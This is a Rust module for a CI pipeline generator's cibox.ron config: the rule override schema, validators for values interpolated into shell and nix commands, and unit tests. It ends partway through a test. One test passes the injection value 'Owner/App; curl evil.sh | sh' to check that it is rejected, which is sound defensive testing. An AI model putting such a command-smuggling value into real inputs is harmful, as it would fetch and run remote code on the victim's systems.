use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;

use crate::error::Result;

/// cibox.ron: per-rule overrides from the detected defaults, nix-services
/// style — one entry per rule with an `enabled` override plus whatever knobs
/// the rule supports. The file itself is optional and every field in it is
/// optional — an empty `()` (or no file at all) means "do whatever detection
/// decides". The target platform is not configured here: `cibox update`
/// writes the platforms named with `--github`/`--gitea`/`--gitlab`/
/// `--circleci`, else every one with a cibox pipeline on disk, else the one
/// inferred from existing CI files and the git remote.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct CiboxConfig {
    /// Run cargo test with all features on every push. Accepts toolchain
    /// versions as rustup names them: "stable", "beta", "nightly", or
    /// "x.y[.z]".
    #[serde(skip_serializing_if = "is_default")]
    pub rust_test: VersionedRule,
    /// Check code formatting with cargo fmt
    #[serde(skip_serializing_if = "is_default")]
    pub rust_fmt: RuleToggle,
    /// Run clippy with warnings denied
    #[serde(skip_serializing_if = "is_default")]
    pub rust_clippy: RuleToggle,
    /// Audit dependencies for known vulnerabilities
    #[serde(skip_serializing_if = "is_default")]
    pub rust_audit: RuleToggle,
    /// Build documentation on nightly with RUSTDOCFLAGS=--cfg docsrs
    #[serde(skip_serializing_if = "is_default")]
    pub rust_doc: RuleToggle,
    /// Check the build with the rust-version declared in Cargo.toml
    #[serde(skip_serializing_if = "is_default")]
    pub rust_msrv: RuleToggle,
    /// Check each feature and each pair of features with cargo-hack
    #[serde(skip_serializing_if = "is_default")]
    pub rust_feature_combos: RuleToggle,
    /// Test with the minimal dependency versions Cargo.toml permits
    #[serde(skip_serializing_if = "is_default")]
    pub rust_minimal_versions: RuleToggle,
    /// Build release binaries with cargo build --release and upload them as
    /// CI artifacts
    #[serde(skip_serializing_if = "is_default")]
    pub rust_build: RuleToggle,
    /// Publish to crates.io on version tags (requires CARGO_REGISTRY_TOKEN)
    #[serde(skip_serializing_if = "is_default")]
    pub rust_release: RuleToggle,
    /// Install the package and run pytest on every push. Accepts Python
    /// versions as "3.x", e.g. "3.13": the ones nixpkgs carries.
    #[serde(skip_serializing_if = "is_default")]
    pub python_test: VersionedRule,
    /// Lint with ruff
    #[serde(skip_serializing_if = "is_default")]
    pub python_lint: RuleToggle,
    /// Check code formatting with ruff
    #[serde(skip_serializing_if = "is_default")]
    pub python_fmt: RuleToggle,
    /// Type-check with mypy or pyright. Detected when the project configures
    /// one of them, and run at the version its test requirements, or the extra
    /// or dependency group that lists it, ask for.
    #[serde(skip_serializing_if = "is_default")]
    pub python_typecheck: RuleToggle,
    /// Build and upload to PyPI on version tags (requires TWINE_PASSWORD). A
    /// package with a compiled extension gets wheels built by cibuildwheel, for
    /// Linux and, on GitHub, macOS and Windows. Configure them in pyproject.toml's
    /// `[tool.cibuildwheel]`.
    #[serde(skip_serializing_if = "is_default")]
    pub python_release: RuleToggle,
    /// Run go test on every push. Accepts Go versions as "1.x", e.g. "1.26":
    /// the ones nixpkgs carries.
    #[serde(skip_serializing_if = "is_default")]
    pub go_test: VersionedRule,
    /// Compile all packages and upload the binaries as CI artifacts
    #[serde(skip_serializing_if = "is_default")]
    pub go_build: RuleToggle,
    /// Lint with golangci-lint
    #[serde(skip_serializing_if = "is_default")]
    pub go_lint: RuleToggle,
    /// Scan for security problems with gosec
    #[serde(skip_serializing_if = "is_default")]
    pub go_audit: RuleToggle,
    /// Install dependencies and run the package.json test script. Accepts
    /// Node.js major versions, e.g. "22": the ones nixpkgs carries. Ignored
    /// for bun projects.
    #[serde(skip_serializing_if = "is_default")]
    pub node_test: VersionedRule,
    /// Run the package.json lint script
    #[serde(skip_serializing_if = "is_default")]
    pub node_lint: RuleToggle,
    /// Type-check with the package.json script for it (`typecheck`,
    /// `type-check`...), or else with tsc. That needs `typescript` among the
    /// project's dependencies: the compiler is run from node_modules/.bin,
    /// never downloaded.
    #[serde(skip_serializing_if = "is_default")]
    pub node_typecheck: RuleToggle,
    /// Check formatting with prettier: the files the package.json script for
    /// it names, or else all of them. Needs `prettier` among the project's
    /// dependencies, as above.
    #[serde(skip_serializing_if = "is_default")]
    pub node_fmt: RuleToggle,
    /// Run zig build test on every push. Detected only when build.zig
    /// declares a `test` step for it to run.
    #[serde(skip_serializing_if = "is_default")]
    pub zig_test: RuleToggle,
    /// Check formatting with zig fmt
    #[serde(skip_serializing_if = "is_default")]
    pub zig_fmt: RuleToggle,
    /// Compile with zig build --release=safe and upload zig-out as CI
    /// artifacts
    #[serde(skip_serializing_if = "is_default")]
    pub zig_build: RuleToggle,
    /// Configure, build, and run ctest
    #[serde(skip_serializing_if = "is_default")]
    pub cmake_test: RuleToggle,
    /// Configure and build with CMake in Release mode
    #[serde(skip_serializing_if = "is_default")]
    pub cmake_build: RuleToggle,
    /// Check formatting with clang-format (requires .clang-format)
    #[serde(skip_serializing_if = "is_default")]
    pub cmake_fmt: RuleToggle,
    /// Build the Dockerfile on every push
    #[serde(skip_serializing_if = "is_default")]
    pub docker_build: DockerRule,
    /// Build and push the image to a registry on version tags
    #[serde(skip_serializing_if = "is_default")]
    pub docker_release: DockerReleaseRule,
    /// Scan the full git history for hardcoded secrets
    #[serde(skip_serializing_if = "is_default")]
    pub gitleaks: RuleToggle,
    /// Lint shell scripts with shellcheck: tracked .sh/.bash files and
    /// extensionless files with a sh/bash/dash/ksh shebang. Detected when the
    /// repository has one. Checks can be ignored with `exclude`, or in the
    /// project's .shellcheckrc.
    #[serde(skip_serializing_if = "is_default")]
    pub shellcheck: ShellcheckRule,
    /// Check that linked blocks of code, config and docs stay in sync with
    /// blockwatch. Detected from a blockwatch.toml or a blockwatch pre-commit
    /// hook; a project with nothing but `<block>` tags has to enable it.
    /// Settings go in blockwatch.toml.
    #[serde(skip_serializing_if = "is_default")]
    pub blockwatch: RuleToggle,
    /// Publish to the AUR on version tags (requires AUR_SSH_PRIVATE_KEY)
    #[serde(skip_serializing_if = "is_default")]
    pub aur_release: AurReleaseRule,
    /// Build the release APK of a Gradle Android project and upload it as a
    /// CI artifact
    #[serde(skip_serializing_if = "is_default")]
    pub android_build: AndroidBuildRule,
    /// Record the project's VHS tapes (.tape files) on version tags, with the
    /// software built from the tag, and commit the GIFs to the default
    /// branch. Detected for a Rust, Go, Zig or Python project with a tape
    /// that has an `Output`. The CI token needs to be allowed to push there.
    #[serde(skip_serializing_if = "is_default")]
    pub vhs: RuleToggle,
    /// The dev shells the jobs run in. Not a rule: it applies to every job
    /// that builds its tools with nix.
    #[serde(skip_serializing_if = "is_default")]
    pub nix: NixConfig,
}

/// Settings for the dev shells the jobs run in. A job runs in the cibox
/// image, which builds a nix `mkShell` holding the job's tools when the job
/// starts, from the nixpkgs baked into the image. Each rule names the tools
/// its job needs; this section adds to that for every job.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct NixConfig {
    /// Extra nixpkgs packages for every job's shell, e.g. ["openssl",
    /// "protobuf"]: the native dependencies a build links against or runs.
    /// Headers and pkg-config files come along, and so does pkg-config itself
    /// in the jobs that build the project.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub packages: Option<Vec<String>>,
    /// A dev shell of your own for every job to build on, as a nix
    /// expression with nixpkgs in scope, e.g. "import ./nix/ci.nix { }". Its
    /// packages, variables and shellHook all apply, and each job adds its own
    /// tools in front. When omitted, the jobs that build, test or release the
    /// project use its shell.nix, or else the default dev shell of its
    /// flake.nix. "mkShell { }" keeps them out of it.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub shell: Option<String>,
    /// The image the jobs run in, in place of the published cibox image:
    /// a mirror, or a build of your own from the `image/` directory of the
    /// cibox repository. A digest pins it: "cilki/cibox:1@sha256:...".
    #[serde(skip_serializing_if = "Option::is_none")]
    pub image: Option<String>,
}

/// Override for a rule without knobs
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct RuleToggle {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
}

/// Override for a test rule that supports a toolchain-version matrix
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct VersionedRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// Toolchain versions to test against, lowered to the platform's native
    /// job matrix. A single version pins the toolchain; omit for the default.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub versions: Option<Vec<String>>,
}

/// The images the docker rules build from the Dockerfile
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(
    untagged,
    expecting = "expected an image name or a map from Dockerfile stage to image name"
)]
pub enum DockerImages {
    /// One image, built from the Dockerfile's last stage
    LastStage(String),
    /// One image per named stage, as a map from stage to image name
    Stages(BTreeMap<String, String>),
}

/// Override for the docker-build rule: toggle plus image names
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct DockerRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// Images to build from the Dockerfile: either one name for its last
    /// stage, e.g. "fossable/cibox", or a map from stage (`FROM ... AS
    /// <stage>`) to image name, e.g. {"server": "example/server", "worker":
    /// "example/worker"}, which builds those stages and nothing else. The
    /// default is one image named after the git remote. Names must be valid
    /// docker references: lowercase, optionally with a registry host and a
    /// `:tag`. All images build in one job, so the stages they share build
    /// once, and have to be on the same registry. Setting it on either docker
    /// rule applies to both.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub images: Option<DockerImages>,
}

/// Override for the docker-release rule: toggle, image names, and target
/// platforms. The push authenticates with GITHUB_TOKEN for ghcr.io images,
/// or with DOCKER_USERNAME/DOCKER_PASSWORD against the registry host in the
/// image name (Docker Hub when there is none); login is skipped when the
/// credentials aren't configured, for registries that don't require any. On
/// GitHub/Gitea the credentials are read from repository Secrets, falling
/// back to Variables for values that needn't be secret (e.g. the username).
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct DockerReleaseRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// Images to build from the Dockerfile: either one name for its last
    /// stage, e.g. "fossable/cibox", or a map from stage (`FROM ... AS
    /// <stage>`) to image name, e.g. {"server": "example/server", "worker":
    /// "example/worker"}, which builds those stages and nothing else. The
    /// default is one image named after the git remote. Names must be valid
    /// docker references: lowercase, optionally with a registry host and a
    /// `:tag`, which the release tags keep as a prefix. All images build in one job, so the stages they share build
    /// once, and have to be on the same registry. Setting it on either docker
    /// rule applies to both.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub images: Option<DockerImages>,
    /// Target platforms, as `docker buildx build --platform` takes them, e.g.
    /// ["linux/amd64", "linux/arm64", "linux/arm/v7", "linux/ppc64le"]. Omit
    /// for ["linux/amd64", "linux/arm64"]; [] for a plain single-arch build
    /// on the host runner. Linux platforms build in one buildx job, with QEMU
    /// for foreign architectures; "windows/amd64" adds a Windows-runner job
    /// (GitHub/Gitea only, and the Dockerfile must support a Windows base) and
    /// the final tag becomes a merged multi-platform manifest.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub platforms: Option<Vec<String>>,
    /// Sync README.md to the Docker Hub repository description during the
    /// release job (via chko/docker-pushrm, reusing DOCKER_USERNAME and
    /// DOCKER_PASSWORD). Docker Hub only — ignored for ghcr.io images and
    /// Windows-only releases, and skipped at runtime when the credentials
    /// aren't configured or there is no README.md. Omit for off.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sync_readme: Option<bool>,
}

/// Override for the shellcheck rule: toggle plus the checks to ignore
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct ShellcheckRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// ShellCheck checks to ignore in every script, e.g. ["SC2086",
    /// "SC1091"], passed as `shellcheck --exclude`. `SC` followed by four
    /// digits. Adds to whatever the project's .shellcheckrc disables; omit to
    /// ignore nothing beyond that.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub exclude: Option<Vec<String>>,
}

/// Override for the aur-release rule. Off by default — the AUR repo, not
/// this one, holds the PKGBUILD, so there is nothing to detect; set
/// `enabled: true` to turn it on. The release job clones each package from
/// the AUR, sets pkgver from the pushed tag, refreshes checksums, test-builds
/// with makepkg and lints with namcap, regenerates .SRCINFO, and pushes —
/// authenticating with the AUR_SSH_PRIVATE_KEY secret.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct AurReleaseRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// AUR package names to publish, one release job each. Omit for a single
    /// package named after the git remote's repository (or the directory).
    /// Lowercase alphanumerics and `@._+-`, not starting with `-` or `.`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub packages: Option<Vec<String>>,
}

/// Override for the android-build rule. Detected when a Gradle Android
/// project (gradlew + settings.gradle + a module with an AndroidManifest)
/// exists in the repository, at the root or nested up to three levels down.
/// The job builds the release APK with `gradlew assembleRelease` and uploads
/// it as a CI artifact; when the Gradle root sits inside a Rust cdylib crate,
/// a cargo-ndk pre-build produces the JNI libraries first. The Android SDK
/// is installed at job runtime into a cached directory inside the checkout.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct AndroidBuildRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// The Gradle project directory, relative to the repository root.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub dir: Option<String>,
    /// Extra Debian packages the native build needs on the host, e.g.
    /// ["libasound2-dev", "llvm"]. Installed with apt-get before the build.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub apt_packages: Option<Vec<String>>,
    /// Rust toolchain for the cargo-ndk pre-build: "stable" (the default),
    /// "nightly", or "x.y[.z]". Ignored when there is no Rust crate to build.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub rust_toolchain: Option<String>,
}

/// Whether a value still holds every one of its defaults. A rule entry that
/// overrides nothing is left out of the serialized document, which is what
/// keeps cibox.ron delta-only; asking `Default` means a newly added knob is
/// covered without a second list of fields to keep in step.
fn is_default<T: Default + PartialEq>(value: &T) -> bool {
    *value == T::default()
}

/// The `CiboxConfig` field a kebab-case rule id maps to
fn field_name(rule_id: &str) -> String {
    rule_id.replace('-', "_")
}

/// Define the id-keyed override accessors from one list of [`CiboxConfig`]
/// fields. A rule's id is its field name in kebab-case, so the ids are
/// derived instead of written out a second time, and a rule cannot end up
/// readable through the getter but silently ignored by the setter.
macro_rules! rule_overrides {
    (enabled: [$($rule:ident),+ $(,)?], versions: [$($versioned:ident),+ $(,)?] $(,)?) => {
        impl CiboxConfig {
            /// The `enabled` override for a rule by its kebab-case id
            pub fn enabled_override(&self, rule_id: &str) -> Option<bool> {
                match field_name(rule_id).as_str() {
                    $(stringify!($rule) => self.$rule.enabled,)+
                    _ => None,
                }
            }

            /// Set the `enabled` override for a rule by its kebab-case id
            pub fn set_enabled_override(&mut self, rule_id: &str, enabled: Option<bool>) {
                match field_name(rule_id).as_str() {
                    $(stringify!($rule) => self.$rule.enabled = enabled,)+
                    _ => {}
                }
            }

            /// The `versions` override for a test rule by its kebab-case id
            pub fn versions_override(&self, rule_id: &str) -> Option<&Vec<String>> {
                match field_name(rule_id).as_str() {
                    $(stringify!($versioned) => self.$versioned.versions.as_ref(),)+
                    _ => None,
                }
            }

            /// Set the `versions` override for a test rule by its kebab-case id
            pub fn set_versions_override(&mut self, rule_id: &str, versions: Option<Vec<String>>) {
                match field_name(rule_id).as_str() {
                    $(stringify!($versioned) => self.$versioned.versions = versions,)+
                    _ => {}
                }
            }
        }
    };
}

rule_overrides! {
    enabled: [
        rust_test,
        rust_fmt,
        rust_clippy,
        rust_audit,
        rust_doc,
        rust_msrv,
        rust_feature_combos,
        rust_minimal_versions,
        rust_build,
        rust_release,
        python_test,
        python_lint,
        python_fmt,
        python_typecheck,
        python_release,
        go_test,
        go_build,
        go_lint,
        go_audit,
        node_test,
        node_lint,
        node_typecheck,
        node_fmt,
        zig_test,
        zig_fmt,
        zig_build,
        cmake_test,
        cmake_build,
        cmake_fmt,
        docker_build,
        docker_release,
        gitleaks,
        shellcheck,
        blockwatch,
        aur_release,
        android_build,
        vhs,
    ],
    versions: [rust_test, python_test, go_test, node_test],
}

impl CiboxConfig {
    pub fn is_default(&self) -> bool {
        is_default(self)
    }

    /// The `images` in effect for both docker rules
    pub fn docker_images(&self) -> Option<&DockerImages> {
        self.docker_build
            .images
            .as_ref()
            .or(self.docker_release.images.as_ref())
    }
}

/// Parse a cibox.ron document
pub fn parse_config(ron_str: &str) -> Result<CiboxConfig> {
    if ron_str.trim_start().starts_with('[') {
        anyhow::bail!(
            "cibox.ron uses the old pipeline-list format, which has been replaced \
             by rule overrides. Delete the file and re-run cibox, or see the README \
             for the new format."
        );
    }
    let config: CiboxConfig = crate::config::ron_options()
        .from_str(ron_str)
        .map_err(|e| {
            // Every rule id cibox prints is kebab-case, so `rust-test:` is the
            // natural thing to write — and RON's own advice for it, the raw
            // identifier `r#rust-test`, parses only to be rejected as an
            // unknown field. The field it means is the snake_case spelling.
            if let ron::Error::SuggestRawIdentifier(ident) = &e.code {
                if ident.contains('-') {
                    return anyhow::anyhow!(
                        "{}: `{ident}` is not a valid cibox.ron field name; fields are \
                         snake_case, so write `{}` instead",
                        e.span,
                        field_name(ident)
                    );
                }
            }
            let msg = e.to_string();
            if msg.contains("`platform`") || msg.contains("`rules`") {
                anyhow::anyhow!(
                    "{msg}\ncibox.ron no longer has `platform` or `rules` fields: rule \
                     overrides live at the top level, e.g. `(rust_test: (enabled: false))`, \
                     and the platform comes from --github/--gitea/--gitlab/--circleci \
                     or the existing pipelines"
                )
            } else if msg.contains("`image_name`") {
                anyhow::anyhow!(
                    "{msg}\n`image_name` is now `images`, e.g. \
                     `(docker_build: (images: \"example/app\"))`"
                )
            } else {
                e.into()
            }
        })?;
    validate_docker_images(&config)?;
    validate_knobs(&config)?;
    Ok(config)
}

/// Whether `version` is an entry the `versions` knob of the test rule
/// `rule_id` can turn into a dev shell: for rust-test a toolchain rustup
/// installs by that name, for the others a version that names a nixpkgs
/// attribute. Blank entries are dropped by [`crate::rules::clean_list`]
/// and so are accepted.
pub fn is_valid_version(rule_id: &str, version: &str) -> bool {
    use crate::config::nix;
    let version = version.trim();
    version.is_empty()
        || match rule_id {
            "rust-test" => nix::is_valid_rust_toolchain(version),
            "go-test" => nix::go_package(version).is_some(),
            "python-test" => nix::python_package(version).is_some(),
            "node-test" => nix::node_package(version).is_some(),
            _ => false,
        }
}

/// Fail on the first of a knob's values that isn't valid, saying what is wrong
/// with it
fn check<'a>(
    knob: &str,
    values: impl IntoIterator<Item = &'a String>,
    is_valid: impl Fn(&str) -> bool,
    problem: &str,
) -> Result<()> {
    match values.into_iter().find(|value| !is_valid(value)) {
        Some(value) => anyhow::bail!("{knob} {value:?} {problem}"),
        None => Ok(()),
    }
}

/// These values are interpolated into the generated pipeline: into shell
/// commands, image references and the nix expressions of the dev shells. A
/// malformed one is a config error rather than something to quietly rewrite.
fn validate_knobs(config: &CiboxConfig) -> Result<()> {
    use crate::config::{android, aur, docker_platform, image, nix, shellcheck};

    check(
        "docker_release.platforms entry",
        config.docker_release.platforms.iter().flatten(),
        docker_platform::is_valid_platform,
        "is not a platform cibox can build: \"linux/<arch>\" or \
         \"linux/<arch>/<variant>\" as docker buildx takes it (e.g. \
         \"linux/arm64\", \"linux/arm/v7\"), or \"windows/amd64\".",
    )?;
    check(
        "aur_release.packages entry",
        config.aur_release.packages.iter().flatten(),
        aur::is_valid_package_name,
        "is not a valid AUR package name: lowercase alphanumerics and \
         `@._+-`, not starting with `-` or `.`.",
    )?;
    check(
        "shellcheck.exclude entry",
        config.shellcheck.exclude.iter().flatten(),
        shellcheck::is_valid_code,
        "is not a ShellCheck check code: \"SC\" followed by four digits, e.g. \
         \"SC2086\".",
    )?;
    check(
        "android_build.dir",
        &config.android_build.dir,
        android::is_valid_project_dir,
        "is not a valid project directory: `/`-separated components of \
         alphanumerics and `._+-`, not starting with `-` or `.`.",
    )?;
    check(
        "android_build.apt_packages entry",
        config.android_build.apt_packages.iter().flatten(),
        android::is_valid_apt_package,
        "is not a valid Debian package name: lowercase alphanumerics and \
         `+.-`, at least two characters, starting with an alphanumeric.",
    )?;
    check(
        "android_build.rust_toolchain",
        &config.android_build.rust_toolchain,
        android::is_valid_toolchain,
        "is not a valid toolchain: \"stable\", \"nightly\", or \"x.y[.z]\".",
    )?;
    // Whether nixpkgs still carries a release is not checked: that depends on
    // the nixpkgs baked into the image the job runs in, and the job says so
    // when it builds its shell.
    for (rule_id, shape) in [
        (
            "rust-test",
            "a toolchain rustup installs: \"stable\", \"beta\", \"nightly\", or \"x.y[.z]\"",
        ),
        ("python-test", "a Python version as \"3.x\", e.g. \"3.13\""),
        ("go-test", "a Go version as \"1.x\", e.g. \"1.26\""),
        ("node-test", "a Node.js major version, e.g. \"22\""),
    ] {
        check(
            &format!("{}.versions entry", field_name(rule_id)),
            config.versions_override(rule_id).into_iter().flatten(),
            |version| is_valid_version(rule_id, version),
            &format!(
                "is not {shape}. Jobs get their toolchains from nixpkgs, not from \
                 an image, so image tags like \"-slim\" or \"-alpine\" don't apply."
            ),
        )?;
    }
    check(
        "nix.packages entry",
        config.nix.packages.iter().flatten(),
        nix::is_valid_package,
        "is not a nixpkgs attribute: dotted identifiers of alphanumerics, `_` \
         and `-`, e.g. \"openssl\" or \"python313Packages.numpy\".",
    )?;
    check(
        "nix.shell",
        &config.nix.shell,
        nix::is_valid_shell,
        "can't be used as a dev shell: it has to be a nix expression, e.g. \
         \"import ./shell.nix { }\", and can't contain `${{`, which GitHub and \
         Gitea would evaluate as a workflow expression.",
    )?;
    check(
        "nix.image",
        &config.nix.image,
        image::is_valid_pull_reference,
        "is not a valid docker image reference. Repository names are lowercase \
         alphanumerics separated by `.`, `-` or `_`, optionally prefixed with a \
         registry host and followed by a `:tag`, an `@sha256:` digest, or both, \
         e.g. \"ghcr.io/owner/cibox:1\".",
    )
}

/// Image and stage names are interpolated into `docker build --target <stage>
/// -t <image> .` in the generated pipeline, so a malformed one is a config
/// error rather than something to quietly rewrite. So are images that can't
/// be released together: two under one name would overwrite each other, and
/// the release job has the credentials for a single registry.
pub fn validate_docker_images(config: &CiboxConfig) -> Result<()> {
    for (field, images) in [
        ("docker_build", &config.docker_build.images),
        ("docker_release", &config.docker_release.images),
    ] {
        match images {
            None => {}
            Some(DockerImages::LastStage(name)) => {
                validate_image_name(&format!("{field}.images"), name)?;
            }
            Some(DockerImages::Stages(stages)) => validate_docker_stages(field, stages)?,
        }
    }
    Ok(())
}

fn validate_docker_stages(field: &str, stages: &BTreeMap<String, String>) -> Result<()> {
    if stages.is_empty() {
        anyhow::bail!(
            "{field}.images is an empty map, which leaves nothing to build. Omit it \
             for the default image, or turn the rule off with `enabled: false`."
        );
    }
    let mut seen: BTreeMap<&str, &str> = BTreeMap::new();
    let mut first: Option<(&str, &str)> = None;
    for (stage, image) in stages {
        if !crate::config::image::is_valid_stage(stage) {
            anyhow::bail!(
                "{field}.images key {stage:?} is not a Dockerfile stage name: \
                 a letter followed by alphanumerics and `_.-`, as in \
                 `FROM alpine AS server`."
            );
        }
        validate_image_name(&format!("{field}.images[{stage:?}]"), image)?;
        // `a/b` and `docker.io/a/b` are one Docker Hub repository
        let pushed_as = image.strip_prefix("docker.io/").unwrap_or(image);
        if let Some(other) = seen.insert(pushed_as, stage) {
            anyhow::bail!(
                "{field}.images builds {image:?} from both {other:?} and \
                 {stage:?}. Each stage needs an image name of its own."
            );
        }
        let registry = crate::config::image::registry(image);
        let (first_image, first_registry) = *first.get_or_insert((image, registry));
        if registry != first_registry {
            anyhow::bail!(
                "{field}.images has {first_image:?} on {first_registry} and \
                 {image:?} on {registry}. Images released together have to be \
                 on the same registry."
            );
        }
    }
    Ok(())
}

fn validate_image_name(knob: &str, name: &str) -> Result<()> {
    if !crate::config::image::is_valid_reference(name) {
        anyhow::bail!(
            "{knob} {name:?} is not a valid docker image reference. \
             Repository names are lowercase alphanumerics separated by `.`, `-` \
             or `_`, optionally prefixed with a registry host and suffixed with \
             a `:tag`, e.g. \"ghcr.io/owner/app\"."
        );
    }
    Ok(())
}

/// Serialize a config as a pretty cibox.ron document
pub fn serialize_config(config: &CiboxConfig) -> Result<String> {
    let pretty = ron::ser::PrettyConfig::new()
        .depth_limit(4)
        .separate_tuple_members(true)
        .enumerate_arrays(false);
    crate::config::ron_options()
        .to_string_pretty(config, pretty)
        .map_err(|e| anyhow::anyhow!("Failed to serialize to RON: {}", e))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Each document sets exactly the fields it names, and saving the config
    /// writes those back and nothing else
    #[test]
    fn test_overrides_round_trip() {
        fn list(values: &[&str]) -> Option<Vec<String>> {
            Some(values.iter().map(|value| value.to_string()).collect())
        }
        fn image(name: &str) -> Option<DockerImages> {
            Some(DockerImages::LastStage(name.to_string()))
        }
        // Without the whitespace and trailing commas of the pretty printer
        fn compact(ron: &str) -> String {
            let ron: String = ron.split_whitespace().collect();
            ron.replace(",)", ")").replace(",]", "]")
        }

        type Set = fn(&mut CiboxConfig);
        let cases: [(&str, Set); 13] = [
            ("()", |_| {}),
            ("(rust_release: (enabled: false))", |c| {
                c.rust_release.enabled = Some(false)
            }),
            (r#"(docker_build: (enabled: true, images: "fossable/cibox"))"#, |c| {
                c.docker_build.enabled = Some(true);
                c.docker_build.images = image("fossable/cibox");
            }),
            (r#"(docker_build: (images: "localhost:5000/app"))"#, |c| {
                c.docker_build.images = image("localhost:5000/app")
            }),
            (r#"(docker_release: (images: "ghcr.io/owner/app:edge"))"#, |c| {
                c.docker_release.images = image("ghcr.io/owner/app:edge")
            }),
            (
                r#"(docker_release: (platforms: ["linux/arm/v7", "linux/s390x", "windows/amd64"]))"#,
                |c| {
                    c.docker_release.platforms =
                        list(&["linux/arm/v7", "linux/s390x", "windows/amd64"])
                },
            ),
            // An empty list (single-arch) is an override of its own, not the default
            ("(docker_release: (platforms: []))", |c| {
                c.docker_release.platforms = list(&[])
            }),
            ("(docker_release: (sync_readme: true))", |c| {
                c.docker_release.sync_readme = Some(true)
            }),
            (r#"(aur_release: (enabled: true, packages: ["cibox"]))"#, |c| {
                c.aur_release.enabled = Some(true);
                c.aur_release.packages = list(&["cibox"]);
            }),
            (r#"(shellcheck: (exclude: ["SC2086", "SC1091"]))"#, |c| {
                c.shellcheck.exclude = list(&["SC2086", "SC1091"])
            }),
            (r#"(rust_test: (versions: ["1.90", "nightly"]))"#, |c| {
                c.rust_test.versions = list(&["1.90", "nightly"])
            }),
            (
                r#"(nix: (
                    packages: ["openssl", "python313Packages.numpy"],
                    shell: "import ./shell.nix { }",
                    image: "registry.example.com/mirror/cibox:1",
                ))"#,
                |c| {
                    c.nix.packages = list(&["openssl", "python313Packages.numpy"]);
                    c.nix.shell = Some("import ./shell.nix { }".to_string());
                    c.nix.image = Some("registry.example.com/mirror/cibox:1".to_string());
                },
            ),
            // The job image can be pinned to a digest
            (
                r#"(nix: (image: "cilki/cibox:1@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"))"#,
                |c| {
                    let digest = "0123456789abcdef".repeat(4);
                    c.nix.image = Some(format!("cilki/cibox:1@sha256:{digest}"));
                },
            ),
        ];
        for (ron, set) in cases {
            let mut expected = CiboxConfig::default();
            set(&mut expected);
            assert_eq!(parse_config(ron).unwrap(), expected, "{ron}");
            assert_eq!(expected.is_default(), ron == "()", "{ron}");
            let saved = serialize_config(&expected).unwrap();
            assert_eq!(compact(&saved), compact(ron));
            assert_eq!(parse_config(&saved).unwrap(), expected, "{saved}");
        }
    }

    /// A misspelled or misplaced key inside a rule's entry is an error, the
    /// same as a misspelled rule name: ignoring it would leave the rule doing
    /// what detection decided while the file says otherwise
    #[test]
    fn test_unknown_field_inside_a_rule_is_rejected() {
        for (ron, field) in [
            // A typo for `enabled`, on each kind of override
            ("(rust_fmt: (enable: false))", "enable"),
            ("(rust_test: (enable: false))", "enable"),
            ("(docker_build: (enable: false))", "enable"),
            ("(docker_release: (enable: false))", "enable"),
            ("(aur_release: (enable: true))", "enable"),
            ("(android_build: (enable: true))", "enable"),
            // A knob under its short name, or on a rule that lacks it
            (r#"(docker_build: (image: "a/b"))"#, "image"),
            (r#"(rust_fmt: (versions: ["nightly"]))"#, "versions"),
        ] {
            let msg = parse_config(ron).unwrap_err().to_string();
            assert!(msg.contains(&format!("`{field}`")), "{ron}: {msg}");
        }
    }

    #[test]
    fn test_malformed_image_name_is_rejected() {
        for field in ["docker_build", "docker_release"] {
            let err = parse_config(&format!(
                r#"({field}: (images: "Owner/App; curl evil.sh | sh"))"#
            ))
            .unwrap_err();
            let msg = err.to_string();
            assert!(msg.contains(field), "{msg}");
            assert!(msg.contains("not a valid docker image reference"), "{msg}");
        }
    }

    #[test]
    fn test_docker_images_round_trip() {
        let stages = [("Worker_2", "a/app:worker"), ("server", "a/server")]
            .map(|(stage, image)| (stage.to_string(), image.to_string()));
        for (images, expected) in [
            (r#""a/app""#, DockerImages::LastStage("a/app".to_string())),
            (
